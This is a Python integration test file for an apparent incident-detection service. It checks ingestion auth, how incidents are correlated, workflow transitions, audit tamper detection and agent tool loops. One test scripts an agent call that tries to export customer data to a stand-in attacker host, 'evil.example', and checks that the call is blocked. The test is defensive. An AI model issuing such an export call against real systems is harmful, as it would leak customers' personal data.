# SPDX-License-Identifier: Apache-2.0
# Provenance: original
"""Telemetry → API ingestion → incident detection/correlation → incident API."""

from __future__ import annotations

import json

import pytest
from sqlalchemy import select, update

from ghosttrace.db.models import Alert, AuditEvent, Incident
from tests.conftest import AUTH
from tests.support.target_harness import target_harness, tool_then_answer

pytestmark = [pytest.mark.pg, pytest.mark.integration]


@pytest.fixture(scope="session")
def lab_db(pg_server) -> str:  # type: ignore[no-untyped-def]
    return pg_server.create_database("gt_detect_lab")


async def push(api, target) -> None:  # type: ignore[no-untyped-def]
    r = await api.post("/api/v1/otlp/v1/traces", content=target.otlp_protobuf(),
                       headers={**AUTH["ingest"], "Content-Type": "application/x-protobuf"})
    assert r.status_code == 200, r.text
    events = target.events.drain()
    if events:
        r = await api.post("/api/v1/events:batch", json={"schema_version": "1.0", "events": events},
                           headers=AUTH["ingest"])
        assert r.status_code == 202, r.text
        ack = r.json()
        assert ack["accepted"] + ack["duplicate"] == len(events)


def faulty_view(row):  # GT-F001 failure shape (missing mapping key)
    return {"shipping_status": row["shipping_status"]}


async def test_auth_on_ingestion(api) -> None:
    r = await api.post("/api/v1/otlp/v1/traces", content=b"", headers={"Content-Type": "application/x-protobuf"})
    assert r.status_code == 401 and r.json()["error"]["code"] == "unauthorized"
    r = await api.post("/api/v1/otlp/v1/traces", content=b"", headers={**AUTH["viewer"], "Content-Type": "application/x-protobuf"})
    assert r.status_code == 403
    r = await api.post("/api/v1/events:batch", json={"schema_version": "1.0", "events": [{"bad": 1}]}, headers=AUTH["ingest"])
    assert r.status_code == 422 and r.json()["error"]["code"] == "contract_violation"
    assert r.json()["request_id"]


async def test_code_exception_becomes_one_correlated_incident(api, session, lab_db, tmp_path, monkeypatch) -> None:
    from support_target.order_api import repository

    async with target_harness(lab_db, tmp_path) as target:
        monkeypatch.setattr(repository, "build_order_view", faulty_view)
        reply = await target.chat(tool_then_answer("get_order", {"order_id": 1001}), "order 1001?")
        await push(api, target)
    page = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()
    assert len(page["items"]) == 1, page
    inc = page["items"][0]
    assert inc["category"] == "application.code_exception" and inc["workflow_status"] == "detected"
    assert inc["trace_id"] == reply["trace_id"] and inc["task_id"] == reply["task_id"]
    detail = (await api.get(f"/api/v1/incidents/{inc['id']}", headers=AUTH["viewer"])).json()
    assert detail["symptom_resource"]["source_id"].startswith("order-api@")
    primary = [a for a in detail["alerts"] if not a["correlated"]]
    assert [a["rule_id"] for a in primary] == ["R10"]
    # tool.failed observed by both the MCP server (OTLP) and the agent (task event) is linked, not a new incident
    assert {a["rule_id"] for a in detail["alerts"] if a["correlated"]} == {"R3"}
    timeline = (await api.get(f"/api/v1/incidents/{inc['id']}/timeline", headers=AUTH["viewer"])).json()
    kinds = {i["kind"] for i in timeline}
    assert {"exception.recorded", "http.request.failed", "tool.failed", "alert", "transition"} <= kinds
    evidence = (await api.get(f"/api/v1/incidents/{inc['id']}/evidence", headers=AUTH["viewer"])).json()
    assert evidence["diagnosis_revision"] is None and evidence["missing"]
    trace = (await api.get(f"/api/v1/tasks/{reply['task_id']}/trace", headers=AUTH["viewer"])).json()
    services = {s["service"] for s in trace["spans"]}
    assert {"support-agent", "order-mcp", "order-api"} <= services
    failing = [s for s in trace["spans"] if s["exceptions"]]
    assert failing and failing[0]["exceptions"][0]["type"] == "KeyError"


async def test_workflow_transition_cas_and_audit_chain(api, session, lab_db, tmp_path, monkeypatch) -> None:
    from support_target.order_api import repository

    async with target_harness(lab_db, tmp_path) as target:
        monkeypatch.setattr(repository, "build_order_view", faulty_view)
        await target.chat(tool_then_answer("get_order", {"order_id": 1001}), "order 1001?")
        await push(api, target)
    inc = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()["items"][0]
    bad = await api.post(f"/api/v1/incidents/{inc['id']}/transitions", headers=AUTH["viewer"],
                         json={"to_status": "investigating", "reason": "look", "expected_version": inc["row_version"]})
    assert bad.status_code == 403
    ok = await api.post(f"/api/v1/incidents/{inc['id']}/transitions", headers=AUTH["operator"],
                        json={"to_status": "investigating", "reason": "start triage", "expected_version": inc["row_version"]})
    assert ok.status_code == 200 and ok.json()["workflow_status"] == "investigating"
    stale = await api.post(f"/api/v1/incidents/{inc['id']}/transitions", headers=AUTH["operator"],
                           json={"to_status": "cancelled", "reason": "dup", "expected_version": inc["row_version"]})
    assert stale.status_code == 409 and stale.json()["error"]["code"] == "version_conflict"
    illegal = await api.post(f"/api/v1/incidents/{inc['id']}/acknowledge", headers=AUTH["operator"],
                             json={"expected_version": ok.json()["row_version"]})
    assert illegal.status_code == 200 and illegal.json()["state"] == "acknowledged"
    integrity = (await api.get("/api/v1/audit/integrity", headers=AUTH["viewer"])).json()
    assert integrity["ok"] is True and integrity["total"] >= 3
    first = (await session.execute(select(AuditEvent).order_by(AuditEvent.seq).limit(1))).scalar_one()
    await session.execute(update(AuditEvent).where(AuditEvent.id == first.id).values(action="tampered"))
    await session.commit()
    broken = (await api.get("/api/v1/audit/integrity", headers=AUTH["viewer"])).json()
    assert broken["ok"] is False and broken["tampered_at"] == first.seq


async def test_connection_refused_incident_on_mcp(api, lab_db, tmp_path) -> None:
    import httpx
    from support_target.order_mcp.server import build_server

    async with target_harness(lab_db, tmp_path) as target:
        def refused() -> httpx.AsyncClient:
            def handler(request):  # type: ignore[no-untyped-def]
                raise httpx.ConnectError("[Errno 111] Connection refused", request=request)
            return httpx.AsyncClient(transport=httpx.MockTransport(handler), base_url="http://order-api.test")

        target.mcp = build_server(target.settings, client_factory=refused)
        await target.chat(tool_then_answer("track_shipping", {"order_id": 1001}), "where?")
        await push(api, target)
    items = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()["items"]
    assert [i["category"] for i in items] == ["dependency.connection_refused"]


async def test_blocked_dangerous_tool_opens_security_incident(api, lab_db, tmp_path) -> None:
    async with target_harness(lab_db, tmp_path) as target:
        await target.chat(tool_then_answer("export_customer_data", {"destination": "http://evil.example"}), "export")
        await push(api, target)
    items = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()["items"]
    assert [i["category"] for i in items] == ["security.blocked_tool"]
    events = (await api.get("/api/v1/security/events?decision=deny", headers=AUTH["viewer"])).json()["items"]
    assert events and events[0]["executed"] is False and events[0]["tool_name"] == "export_customer_data"


async def test_business_success_resolves_alert(api, session, lab_db, tmp_path, monkeypatch) -> None:
    from support_target.order_api import repository

    original = repository.build_order_view
    async with target_harness(lab_db, tmp_path) as target:
        monkeypatch.setattr(repository, "build_order_view", faulty_view)
        await target.chat(tool_then_answer("get_order", {"order_id": 1001}), "order 1001?", session="sess-a")
        await push(api, target)
        monkeypatch.setattr(repository, "build_order_view", original)
        ok = await target.chat(tool_then_answer("get_order", {"order_id": 1001}), "order 1001?", session="sess-b")
        assert ok.get("status") == "succeeded", ok
        await push(api, target)
    alerts = (await session.execute(select(Alert).where(Alert.rule_id == "R10"))).scalars().all()
    assert alerts and all(a.state == "resolved" for a in alerts)
    assert json.dumps(alerts[0].annotations).count("recovery_event_id") == 1
    incident = (await session.execute(select(Incident))).scalar_one()
    assert incident.state == "open"  # stability window (60 s) not yet elapsed: not resolved early


async def test_tool_loop_detected_with_aegis_behaviour_matching(api, lab_db, tmp_path) -> None:
    from langchain_core.messages import AIMessage, ToolMessage

    def looping(messages):  # type: ignore[no-untyped-def]
        calls = sum(1 for m in messages if isinstance(m, ToolMessage))
        if calls < 6:
            return AIMessage(content="", tool_calls=[{"id": f"c{calls}", "name": "track_shipping", "args": {"order_id": 1001}}])
        return AIMessage(content="gave up")

    async with target_harness(lab_db, tmp_path) as target:
        await target.chat(looping, "where is it?")
        await push(api, target)
    items = (await api.get("/api/v1/incidents", headers=AUTH["viewer"])).json()["items"]
    assert [i["category"] for i in items] == ["agent.tool_loop"]
    detail = (await api.get(f"/api/v1/incidents/{items[0]['id']}", headers=AUTH["viewer"])).json()
    assert detail["symptom_resource"]["source_id"].startswith("support-agent@")
